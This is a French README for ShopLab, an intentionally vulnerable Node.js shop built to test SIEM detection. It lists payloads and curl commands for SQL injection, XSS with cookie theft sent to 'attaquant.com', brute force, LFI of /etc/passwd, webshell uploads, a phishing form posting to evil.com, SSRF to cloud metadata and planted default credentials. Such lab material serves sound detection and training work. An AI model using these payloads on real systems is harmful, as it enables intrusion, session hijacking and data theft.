# 🛒 ShopLab — Lab SIEM E-commerce vulnérable

Boutique e-commerce Node.js/Express intentionnellement vulnérable, conçue pour tester la détection d'un SIEM.

---

## 🚀 Démarrage rapide

```bash
git clone <repo> && cd shoplab
docker compose up --build
```

| Service      | URL                          | Identifiants        |
|--------------|------------------------------|---------------------|
| Boutique     | http://localhost:3000        | —                   |
| Admin        | http://localhost:3000/admin  | admin / admin123    |
| phpMyAdmin   | http://localhost:8080        | root / root123      |
| MySQL        | localhost:3306               | shoplab / shoplab123|

### Comptes utilisateurs pré-créés

| Username | Password     | Rôle  |
|----------|--------------|-------|
| admin    | admin123     | admin |
| alice    | password1    | user  |
| bob      | 123456       | user  |
| charlie  | charlie2024  | user  |

---

## 🗺️ Cartographie des vulnérabilités

### 1. Injections SQL (SQLi)

#### 1.1 SQLi dans la recherche produits (non préparée)
**URL :** `GET /products?search=<PAYLOAD>`

```
# Union-based : extraire les users
/products?search=' UNION SELECT id,username,password,email,5,6,7,8,9 FROM users-- -

# Error-based
/products?search=' AND extractvalue(1,concat(0x7e,version()))-- -

# Boolean-based blind
/products?search=' AND 1=1-- -
/products?search=' AND 1=2-- -
```

#### 1.2 SQLi dans le tri (ORDER BY injection)
**URL :** `GET /products?sort=<PAYLOAD>`

```
# Time-based blind (déclenche une pause de 5s détectable dans les logs)
/products?sort=id,(SELECT SLEEP(5))

# Lire les tables
/products?sort=(SELECT table_name FROM information_schema.tables LIMIT 1)
```

#### 1.3 SQLi dans l'API de recherche
**URL :** `GET /api/search?q=<PAYLOAD>`

```
curl "http://localhost:3000/api/search?q=' UNION SELECT 1,username,password,4 FROM users-- -"
```

---

### 2. XSS — Cross-Site Scripting

#### 2.1 XSS Réfléchi (reflected)
**URL :** `GET /products?search=<PAYLOAD>`

```
/products?search=<script>alert(document.cookie)</script>
/products?search=<img src=x onerror=alert(1)>

# Injection dans variable JS (contexte non échappé)
/products?search=";alert(document.cookie)//
```

#### 2.2 XSS Stocké (stored) — Reviews produits
**URL :** `POST /product/:id/review` (nécessite un compte)

```bash
curl -b "connect.sid=<SESSION>" -X POST http://localhost:3000/product/1/review \
  -d "content=<script>fetch('http://attaquant.com/?c='+document.cookie)</script>&rating=5"
```

Payload de vol de session (cookieHttpOnly=false) :
```html
<script>
  var i = new Image();
  i.src = 'http://attaquant.com/steal?c=' + document.cookie;
</script>
```

---

### 3. Auth & Sessions

#### 3.1 Brute Force login (aucun rate limiting)
```bash
# Hydra
hydra -L users.txt -P rockyou.txt http-post-form \
  "localhost:3000/auth/login:username=^USER^&password=^PASS^&next=/:Mot de passe incorrect"

# Burp Intruder ou script simple
for pass in password1 123456 admin123 letmein; do
  curl -s -X POST http://localhost:3000/auth/login \
    -d "username=alice&password=$pass" | grep -q "Mon profil" && echo "FOUND: $pass"
done
```

#### 3.2 Énumération d'utilisateurs
Messages d'erreur différenciés :
- `"Utilisateur introuvable"` → le compte n'existe pas
- `"Mot de passe incorrect"` → le compte existe

```bash
for user in admin alice bob root test; do
  msg=$(curl -s -X POST http://localhost:3000/auth/login \
    -d "username=$user&password=faux" | grep -o 'introuvable\|incorrect')
  echo "$user → $msg"
done
```

#### 3.3 Token de reset prévisible
```bash
# Demander un reset
curl -X POST http://localhost:3000/auth/forgot -d "email=alice@example.com"
# Le token est affiché en réponse (timestamp base64) → prédictible
# Bruteforcer la plage de timestamps autour de l'heure actuelle
python3 -c "
import base64, time
for i in range(-5, 5):
    ts = int((time.time() + i) * 1000)
    print(base64.b64encode(str(ts).encode()).decode())
"
```

#### 3.4 Open Redirect
```
POST /auth/login
body: username=alice&password=password1&next=http://evil.com
```

#### 3.5 Session Fixation
La session n'est pas régénérée après login → l'ID de session pré-login reste valide post-login.

#### 3.6 Bypass admin via header
```bash
curl http://localhost:3000/admin \
  -H "X-Admin-Override: admin-debug-token-2024"
```

---

### 4. IDOR — Insecure Direct Object Reference

#### 4.1 Consultation des commandes d'autres utilisateurs
```bash
# Voir les commandes de l'user ID 1 (admin) sans être admin
curl -b "connect.sid=<SESSION_BOB>" \
  "http://localhost:3000/account/orders?user_id=1"
```

#### 4.2 API user sans auth
```bash
# Lister tous les utilisateurs un par un
for id in 1 2 3 4 5; do
  curl -s "http://localhost:3000/api/user/$id"
done
```

#### 4.3 Export complet des users (token statique)
```bash
curl "http://localhost:3000/api/export/users?token=export-2024"
# Retourne tous les utilisateurs avec mots de passe en clair
```

---

### 5. LFI — Local File Inclusion

**URL :** `GET /page?name=<PAYLOAD>`

```bash
# Traversal basique
curl "http://localhost:3000/page?name=../../../etc/passwd"
curl "http://localhost:3000/page?name=../../../../etc/hosts"

# Lire les sources de l'app
curl "http://localhost:3000/page?name=../../routes/auth"

# Null byte (selon config)
curl "http://localhost:3000/page?name=../../../etc/passwd%00"
```

---

### 6. Upload malveillant

**URL :** `POST /admin/upload` (nécessite session admin)

```bash
# Upload d'un webshell JS (exécutable si le serveur sert les .js)
echo 'require("child_process").exec(require("url").parse(require("http").IncomingMessage).searchParams.get("cmd"), (e,o)=>process.stdout.write(o))' > shell.js

curl -b "connect.sid=<ADMIN_SESSION>" \
  -F "file=@shell.js" \
  http://localhost:3000/admin/upload

# Le fichier est accessible à :
curl "http://localhost:3000/uploads/shell.js"

# Upload d'un fichier HTML (phishing hébergé)
echo '<form action="http://evil.com/steal" method="POST"><input name="password"></form>' > phish.html
curl -b "connect.sid=<ADMIN_SESSION>" -F "file=@phish.html" http://localhost:3000/admin/upload
```

---

### 7. SSRF — Server-Side Request Forgery

**URL :** `POST /newsletter` avec `webhook_url`

```bash
# Scanner le réseau interne (détectable par le SIEM via timeouts/connexions inhabituelles)
curl -X POST http://localhost:3000/newsletter \
  -d "email=test@test.com&webhook_url=http://db:3306"

curl -X POST http://localhost:3000/newsletter \
  -d "email=test@test.com&webhook_url=http://169.254.169.254/latest/meta-data/"

curl -X POST http://localhost:3000/newsletter \
  -d "email=test@test.com&webhook_url=http://phpmyadmin:80/index.php"

# Exfiltration via SSRF vers serveur externe
curl -X POST http://localhost:3000/newsletter \
  -d "email=test@test.com&webhook_url=http://<VOTRE_IP>:8888/ssrf"
```

---

### 8. Mauvaises configurations

#### 8.1 Headers exposés
```bash
curl -I http://localhost:3000
# → X-Powered-By: Express/ShopLab-v1.0
# → Server: ShopLab-NodeJS/18.0
# → Access-Control-Allow-Origin: *
```

#### 8.2 Endpoint debug exposé
```bash
# Infos sans token
curl "http://localhost:3000/__debug"

# Infos complètes avec token (variables d'environnement + credentials DB)
curl "http://localhost:3000/__debug?token=admin-debug-token-2024"
```

#### 8.3 Health check verbeux
```bash
curl "http://localhost:3000/api/health"
# → Retourne host DB, version Node, uptime, env…
```

#### 8.4 Console SQL admin (Remote Code Execution via SQL)
```bash
curl -b "connect.sid=<ADMIN_SESSION>" -X POST http://localhost:3000/admin/sql \
  -d "query=SELECT @@datadir"

# Écriture de fichier (si privilèges FILE)
curl -b "connect.sid=<ADMIN_SESSION>" -X POST http://localhost:3000/admin/sql \
  -d "query=SELECT '<?php system(\$_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/shell.php'"
```

#### 8.5 Mise à jour de prix sans vrai auth (n'importe quelle API key acceptée)
```bash
curl -X POST http://localhost:3000/api/product/1/price \
  -H "X-Api-Key: anything" \
  -d "price=0.01"
```

---

## 📡 Scénarios d'attaque complets pour le SIEM

### Scénario A — Reconnaissance + SQLi automatisée
Simule sqlmap ou un scanner :
```bash
# 1. Reconnaissance passive
curl -I http://localhost:3000
curl http://localhost:3000/api/health
curl http://localhost:3000/__debug

# 2. Détection SQLi
curl "http://localhost:3000/products?search='"
curl "http://localhost:3000/products?search='' OR 1=1-- -"
curl "http://localhost:3000/products?sort=id,SLEEP(3)"

# 3. Exploitation
curl "http://localhost:3000/api/search?q=' UNION SELECT 1,username,password,4 FROM users-- -"
```

### Scénario B — Brute Force + Lateral Movement
```bash
# 1. Brute force
for p in 123456 password admin admin123 password1; do
  curl -s -c /tmp/jar -X POST http://localhost:3000/auth/login \
    -d "username=admin&password=$p" -L | grep -q "Dashboard" && echo "PWNED: $p" && break
done

# 2. Accès admin → dump users
curl -b /tmp/jar "http://localhost:3000/api/export/users?token=export-2024"

# 3. IDOR sur les commandes
curl -b /tmp/jar "http://localhost:3000/account/orders?user_id=2"
```

### Scénario C — XSS Stocké + Session Hijack
```bash
# 1. Injecter le payload XSS (nécessite compte standard)
curl -c /tmp/alice -X POST http://localhost:3000/auth/login \
  -d "username=alice&password=password1"

curl -b /tmp/alice -X POST http://localhost:3000/product/1/review \
  -d 'content=<script>var x=new Image();x.src="http://attaquant.com/?c="+document.cookie;</script>&rating=1'

# 2. La victime visite /product/1 → son cookie est exfiltré
```

### Scénario D — Upload + LFI + SSRF (chaîne)
```bash
# 1. LFI pour lire la config
curl "http://localhost:3000/page?name=../../../../proc/self/environ"

# 2. Upload webshell
curl -b /tmp/admin -F "file=@shell.js" http://localhost:3000/admin/upload

# 3. SSRF pour scanner le réseau interne
curl -X POST http://localhost:3000/newsletter \
  -d "email=a@b.com&webhook_url=http://db:3306/test"
```

---

## 🔧 Commandes utiles

```bash
# Voir les logs en temps réel
docker logs -f shoplab_app

# Accès shell dans le conteneur
docker exec -it shoplab_app sh

# Accès MySQL directement
docker exec -it shoplab_db mysql -u shoplab -pshoplab123 shoplab

# Reset complet (repart de zéro)
docker compose down -v && docker compose up --build

# Voir les fichiers uploadés
docker exec shoplab_app ls -la /app/src/public/uploads/
```

---

## ⚠️ Avertissement

Ce projet est **uniquement destiné à des tests en environnement isolé**. Ne jamais exposer ce service sur Internet ou sur un réseau de production.
